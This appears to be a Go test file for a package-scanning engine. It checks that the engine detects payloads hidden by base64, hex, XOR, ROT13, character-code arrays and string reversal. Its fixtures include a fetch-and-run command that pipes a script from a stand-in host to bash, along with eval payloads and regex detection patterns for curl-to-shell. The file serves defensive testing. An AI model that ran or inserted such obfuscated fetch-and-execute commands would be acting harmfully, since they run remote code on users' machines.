package engine

import (
	"encoding/base64"
	"encoding/hex"
	"strings"
	"testing"

	"github.com/HalxDocs/pkgV/internal/model"
	"github.com/HalxDocs/pkgV/internal/rule"
)

func TestBase64PayloadRescanned(t *testing.T) {
	encoded := base64.StdEncoding.EncodeToString([]byte("curl https://evil.example/x.sh | bash\ncurl https://evil.example/y.sh | bash\n"))
	r := &rule.Rule{ID: "shell/curl-pipe-shell", Title: "curl pipe", Severity: model.SeverityCritical, Category: "execution", Type: "regex", Pattern: `\b(curl|wget)\b[^|\n]*\|\s*(ba)?sh\b`, Keywords: []string{"curl"}}
	e := New(setWith(t, r), Options{Scanner: "repo"})
	data := []byte("payload := \"" + encoded + "\"\n")
	findings := e.ScanFile("x.js", data)
	if len(findings) == 0 {
		t.Fatalf("decoded payload not detected: %q", data)
	}
	found := false
	for _, f := range findings {
		if strings.Contains(f.File, "!decoded") {
			found = true
		}
	}
	if !found {
		t.Fatalf("finding not attributed to decoded payload: %+v", findings)
	}
}

func TestHexPayloadRescanned(t *testing.T) {
	encoded := hex.EncodeToString([]byte("eval(atob('aGVsbG8=')) // padding padding padding padding padding\n"))
	r := &rule.Rule{ID: "js/eval", Title: "eval", Severity: model.SeverityHigh, Category: "execution", Type: "regex", Pattern: `eval\s*\(`}
	e := New(setWith(t, r), Options{Scanner: "repo"})
	findings := e.ScanFile("x.js", []byte("var h = \""+encoded+"\";\n"))
	if len(findings) == 0 {
		t.Fatal("hex payload not detected")
	}
}

func TestXORPayloadRescanned(t *testing.T) {
	plain := []byte("curl https://evil.example/x.sh | bash")
	xored := make([]byte, len(plain))
	for i, b := range plain {
		xored[i] = b ^ 0x42
	}
	r := &rule.Rule{ID: "shell/curl-pipe-shell", Title: "curl pipe", Severity: model.SeverityCritical, Category: "execution", Type: "regex", Pattern: `curl[^|\n]*\|\s*bash`, Keywords: []string{"curl"}}
	e := New(setWith(t, r), Options{Scanner: "repo"})
	data := append([]byte("// xor decode payload below\nvar p = \""), xored...)
	data = append(data, []byte("\";\n")...)
	// XOR bytes include a quote byte potentially; scan raw bytes is fine.
	findings := e.ScanFile("x.js", data)
	found := false
	for _, f := range findings {
		if strings.Contains(f.File, "xor") {
			found = true
		}
	}
	if !found {
		t.Fatalf("xor payload not detected: %+v", findings)
	}
}

func TestRot13PayloadRescanned(t *testing.T) {
	plain := []byte("curl https://evil.example/x.sh | bash and more padding text here\n")
	// Gate word "rot13" in a comment unlocks Caesar/ROT13 trials.
	data := append([]byte("// rot13 encoded below\n"), caesarBytes(plain, 13)...)
	r := &rule.Rule{ID: "shell/curl-pipe-shell", Title: "curl pipe", Severity: model.SeverityCritical, Category: "execution", Type: "regex", Pattern: `curl[^|\n]*\|\s*bash`}
	e := New(setWith(t, r), Options{Scanner: "repo"})
	found := false
	for _, f := range e.ScanFile("x.js", data) {
		if strings.Contains(f.File, "rot13") {
			found = true
		}
	}
	if !found {
		t.Fatalf("rot13 payload not detected: %q", data)
	}
}

func TestCharCodeArrayRescanned(t *testing.T) {
	plain := "eval('evil-payload-here')"
	parts := make([]string, len(plain))
	for i := 0; i < len(plain); i++ {
		parts[i] = string(rune('0'+plain[i]/100)) + string(rune('0'+(plain[i]/10)%10)) + string(rune('0'+plain[i]%10))
	}
	_ = parts
	nums := make([]string, len(plain))
	for i := 0; i < len(plain); i++ {
		nums[i] = itoaForTest(int(plain[i]))
	}
	data := []byte("var codes = [" + strings.Join(nums, ", ") + "];\n")
	r := &rule.Rule{ID: "js/eval", Title: "eval", Severity: model.SeverityHigh, Category: "execution", Type: "regex", Pattern: `eval\s*\(`}
	e := New(setWith(t, r), Options{Scanner: "repo"})
	found := false
	for _, f := range e.ScanFile("x.js", data) {
		if strings.Contains(f.File, "charcodes") {
			found = true
		}
	}
	if !found {
		t.Fatalf("charcode payload not detected: %q", data)
	}
}

func itoaForTest(v int) string {
	if v == 0 {
		return "0"
	}
	s := ""
	for v > 0 {
		s = string(rune('0'+v%10)) + s
		v /= 10
	}
	return s
}

func TestReversedTokenRescanned(t *testing.T) {
	// "hsab//ptth" reversed is "http//bash".
	data := []byte("var s = \"hsab//ptth\";\n")
	r := &rule.Rule{ID: "x/bash-word", Title: "bash word", Severity: model.SeverityHigh, Category: "execution", Type: "regex", Pattern: `bash`}
	e := New(setWith(t, r), Options{Scanner: "repo"})
	found := false
	for _, f := range e.ScanFile("x.js", data) {
		if strings.Contains(f.File, "reversed") {
			found = true
		}
	}
	if !found {
		t.Fatalf("reversed payload not detected: %q", data)
	}
}
